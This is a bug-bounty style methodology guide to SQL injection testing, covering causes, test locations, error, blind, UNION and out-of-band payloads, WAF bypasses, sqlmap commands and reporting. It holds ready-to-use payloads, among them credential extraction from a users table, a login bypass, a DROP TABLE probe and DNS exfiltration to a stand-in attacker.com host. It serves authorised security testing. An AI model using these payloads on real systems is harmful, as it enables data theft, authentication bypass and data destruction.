# SQL Injection

## Overview
SQL injection occurs when user-supplied input is incorporated into database queries without proper parameterization, allowing attackers to manipulate query logic, extract data, or execute OS commands.

---

## Why It Happens
- String concatenation used to build queries instead of parameterized queries / prepared statements
- ORM misuse (raw query methods like `raw()`, `execute()`)
- Stored procedures built with dynamic SQL
- Second-order injection: input stored safely but later used unsafely in another query
- Type conversion bypasses: numeric parameters not cast before insertion

---

## Testing Mindset
- SQLi is less common in modern apps but still appears in: legacy endpoints, search/filter functions, admin panels, mobile API backends, import/export, report generators
- Error-based SQLi is rare; blind boolean/time-based is more common
- Second-order SQLi: inject in registration/profile, trigger in another feature
- Look for numeric parameters — they often skip sanitization
- ORM apps can still be vulnerable via `ORDER BY`, `LIKE`, `GROUP BY` clauses where parameterization is commonly skipped

---

## Where To Test
- Login forms
- Search bars and filters
- Numeric ID parameters in URLs
- `ORDER BY` / sort parameters
- Date range filters
- REST API query parameters
- JSON body parameters fed to database queries
- Cookie values used in queries
- HTTP headers (User-Agent, X-Forwarded-For, Referer) stored in DB
- GraphQL arguments
- XML/JSON import features
- Password reset with username/email lookup

---

## Testing Methodology

### Step 1 — Inject Probe Characters
Inject into every parameter, one at a time:
```
'
''
`
"
\
;
-- 
#
/*
1'1
1 AND 1=1
1 AND 1=2
1 OR 1=1
```
Observe: errors, empty results, changed behavior between `1=1` (true) and `1=2` (false).

### Step 2 — Error-Based Detection
```sql
'         -- syntax error if unparameterized
' OR '1'='1
1' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -   (MySQL)
1' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))-- -  (MSSQL)
```
Any database error message with table names, column names, or version info = confirmed SQLi.

### Step 3 — Boolean-Based Blind
```sql
-- True condition (normal response)
1 AND 1=1

-- False condition (different/empty response)
1 AND 1=2

-- String extraction bit by bit
1 AND SUBSTRING(username,1,1)='a'
1 AND ASCII(SUBSTRING(version(),1,1))>50
```
Compare response length/content between true and false conditions.

### Step 4 — Time-Based Blind
When no visual difference exists between true/false:
```sql
-- MySQL
1 AND SLEEP(5)
1' AND SLEEP(5)-- -

-- MSSQL
1; WAITFOR DELAY '0:0:5'--

-- PostgreSQL
1; SELECT pg_sleep(5)--

-- Oracle
1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)
```
A 5-second delay = confirmed SQLi.

### Step 5 — UNION-Based Extraction
```sql
-- First find number of columns
1 ORDER BY 1--
1 ORDER BY 2--
...until error

-- Find visible column
1 UNION SELECT NULL,NULL,NULL--
1 UNION SELECT 'a',NULL,NULL--

-- Extract data
1 UNION SELECT username,password,NULL FROM users--
1 UNION SELECT table_name,NULL,NULL FROM information_schema.tables--
```

### Step 6 — Out-of-Band (OOB) SQLi
When no response difference is visible:
```sql
-- MySQL (DNS exfil via LOAD_FILE / INTO OUTFILE)
1 AND LOAD_FILE(CONCAT('\\\\',version(),'.attacker.com\\a'))

-- MSSQL
exec master..xp_dirtree '\\attacker.com\a'
```
Monitor Burp Collaborator for DNS interactions.

### Step 7 — Second-Order SQLi
- Register username: `admin'--`
- Log in as that user
- Trigger a feature that queries by username (e.g., "update my profile" or "display account name")
- The stored payload executes in the second query

### Step 8 — SQLi in Non-Standard Locations
- `Cookie: session=1' AND SLEEP(5)--`
- `X-Forwarded-For: 1' AND SLEEP(5)--`
- `User-Agent: Mozilla' AND SLEEP(5)--`
- JSON: `{"id": "1 AND SLEEP(5)--"}`
- XML body parameters

---

## Filter / WAF / Validation Bypass

When a WAF or input filter blocks classic payloads, mutate the syntax while preserving meaning.

- **Whitespace alternatives**: `/**/`, `%09`, `%0a`, `%0c`, `%0d`, `%a0`, parentheses `UNION(SELECT(1))`, comment-splitting `UN/**/ION`.
- **Case & inline comments**: `UnIoN`, `sEl/**/eCt`, MySQL version comments `/*!50000UNION*/`.
- **Encoding layers**: URL, double-URL, Unicode (`%u0027`), hex (`0x61646d696e`), `CHAR()`/`CONCAT()` to rebuild blocked strings.
- **Keyword avoidance**: `||`/`&&` for `OR`/`AND`, `LIKE`/`RLIKE`/`REGEXP` for `=`, `UNION` via `SELECT ... INTO`, stacked queries where allowed.
- **Logic without quotes**: numeric context, `ascii()`, `substring()`, backtick-quoted identifiers, `0x` hex literals.
- **Out-of-band & time-based** when responses are filtered: DNS exfil (`LOAD_FILE`, `xp_dirtree`), `SLEEP()`/`pg_sleep()`/`WAITFOR DELAY`.
- **Tooling**: `sqlmap --tamper=space2comment,charencode,between,randomcase` chains these automatically.

---

## Practical Test Cases

- `?id=1'` — error?
- `?id=1 AND SLEEP(5)-- -` — delay?
- `?search=test' OR '1'='1` — returns all records?
- `?sort=name; DROP TABLE users--` — error or change?
- `?id=1 UNION SELECT 1,2,3--` — visible numbers in response?
- `?id=1 UNION SELECT username,password,3 FROM users--`
- Change `id=5` to `id=5-4` — if `id=1` returns same result, arithmetic is evaluated
- `?date=2024-01-01' AND SLEEP(5)--`
- JSON body: `{"user_id": "1 OR 1=1"}`
- Login: `admin'--` as username (comment out password check)
- `?order=name,(SELECT SLEEP(5))--`

---

## Burp Suite Testing

- **Scanner**: run active scan on numeric/string parameters — good SQLi detection
- **Repeater**: manually test payloads, compare response length with true vs false conditions
- **Comparer**: diff responses from `1=1` vs `1=2` boolean tests
- **Intruder**: iterate through a SQLi payload wordlist (`SecLists/Fuzzing/SQLi/`)
- **Logger**: identify all parameters being sent to the server

---

## Automation Ideas

```bash
# sqlmap — primary automation tool
sqlmap -u "https://target.com/item?id=1" --dbs --batch --level=2 --risk=2
sqlmap -u "https://target.com/item?id=1" -D dbname -T users --dump

# With Burp-captured request
sqlmap -r request.txt --dbs --batch

# POST body
sqlmap -u "https://target.com/login" --data="user=1&pass=1" --dbs

# Cookie injection
sqlmap -u "https://target.com/" --cookie="session=1*" --dbs
```

- `ghauri` — modern sqlmap alternative with better WAF bypass
- `nuclei -t vulnerabilities/sqli/` for quick detection

---

## Common Developer Mistakes

- Using `ORDER BY $column` with user input (ORM often skips parameterization here)
- `LIKE '%$search%'` with string concatenation
- Raw queries in ORM: `db.raw("SELECT * FROM users WHERE id = " + id)`
- Stored procedures that build dynamic SQL internally
- Trusting numeric type cast: `intval($_GET['id'])` — still exploitable via `1 AND SLEEP(5)`
- Sanitizing on input but executing stored values later (second-order)

---

## Real Bug Bounty Scenarios

- **Numeric parameter**: `?product_id=1 AND SLEEP(5)` → 5s delay → time-based blind SQLi → extracted user table via sqlmap
- **ORDER BY clause**: `?sort=name,(SELECT SLEEP(5))` → developer used string concat for sort column
- **Header injection**: `X-Forwarded-For` logged to DB without sanitization → second-order SQLi in admin log viewer
- **JSON body SQLi**: `{"filter": {"name": "test' OR 1=1--"}}` → returns all records regardless of filter
- **Login bypass**: `username=admin'--&password=anything` → password check commented out

---

## Chaining Opportunities

- **SQLi → RCE**: `INTO OUTFILE` or `xp_cmdshell` (MSSQL)
- **SQLi → Account Takeover**: extract password hashes, crack offline
- **SQLi + SSRF**: OOB data exfil via DNS
- **SQLi → Information Disclosure**: database version, table names, internal data
- **Second-Order SQLi + IDOR**: register username that exploits another user's query context

---

## Reporting Notes

- **Impact**: data breach, authentication bypass, potential RCE
- **Evidence**: proof of data extraction (database version, table names, or user records); blind SQLi — show time delay
- **PoC**: exact request with payload, exact response diff or timing evidence
- **Severity**: P1 if data extracted or auth bypass; P2 for blind/confirmed SQLi without immediate data access

---

## References

- [PortSwigger SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PayloadsAllTheThings SQLi](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [sqlmap](https://github.com/sqlmapproject/sqlmap)
